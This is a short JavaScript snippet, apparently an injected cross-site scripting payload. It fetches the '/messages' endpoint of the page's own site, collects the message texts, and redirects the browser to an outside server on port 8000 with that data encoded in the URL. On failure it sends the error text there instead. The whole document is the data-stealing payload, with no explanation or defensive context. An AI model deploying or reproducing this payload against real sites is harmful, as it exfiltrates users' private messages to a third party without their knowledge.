(async () => {
  try {
    const r = await fetch('/messages');
    const j = await r.json();
    const msgs = j.messages.map(m => m.message).join('\n');
    location = 'http://server.xdarksyderx.com:8000/' + encodeURIComponent(msgs);
  } catch (e) {
    location = 'http://server.xdarksyderx.com:8000/' + encodeURIComponent(String(e));
  }
})();
